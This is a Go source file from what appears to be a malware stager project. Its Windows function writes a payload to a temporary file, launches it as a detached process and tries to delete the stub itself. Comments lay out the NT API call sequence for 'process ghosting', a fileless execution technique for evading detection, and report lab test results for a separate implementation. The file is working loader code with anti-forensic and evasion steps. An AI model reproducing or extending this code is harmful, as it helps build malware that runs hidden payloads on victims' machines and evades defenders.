//go:build windows

package staging

import (
	"os"
	"os/exec"
)

// execAndCleanup on Windows stages the payload to a temp file and spawns it as
// a child process, then returns (the caller is expected to exit). Windows
// cannot delete a running image, and syscall.Exec does not exist, so the
// image-replacement model used on Unix does not apply.
//
// REST-GAP: this is a temp-file exec, NOT the delete-pending "process ghosting"
// described in the blueprint (which requires NtCreateSection over a
// delete-pending handle and is implemented as a separate BOF, not here). The
// payload file therefore leaks to disk and stub self-deletion is best-effort.
// Honest status: staged delivery works on Windows; fileless/ghosted execution
// is a documented gap.
//
// Upgrade path: bof-src/ghosting/ implements the canonical delete-pending
// ghosting sequence (NtCreateFile → set delete-disposition → NtWriteFile →
// NtCreateSection(SEC_IMAGE) → NtClose → NtCreateProcessEx). Its file-side steps
// (delete-pending → section → file-gone) are runtime-confirmed; but *ghosted
// execution* remains unverified — on the ARM64 x64-emulation lab host the
// section-based create is accepted (STATUS_IMAGE_MACHINE_TYPE_MISMATCH) yet the
// emulated image never actually runs, and the NtCreateUserProcess by-path
// fallback hits STATUS_SHARING_VIOLATION against the write handle. Closing this
// gap needs a native-x64 host. See bof-src/ghosting/README.md "Rest-gaps" for
// the full runtime evidence. Wiring that path in here (or invoking it as a BOF)
// is deliberately NOT done in this pure-Go stub — no behaviour change is claimed.
func execAndCleanup(payload []byte, argv []string) error {
	path, err := writeTempExec(payload)
	if err != nil {
		return err
	}

	var args []string
	if len(argv) > 1 {
		args = argv[1:]
	}
	cmd := exec.Command(path, args...)
	cmd.Env = os.Environ()
	if err := cmd.Start(); err != nil {
		return err
	}
	// Detach: don't wait for the child. Best-effort stub self-delete (will fail
	// for the running image — expected on Windows).
	_ = SelfDelete()
	return nil
}
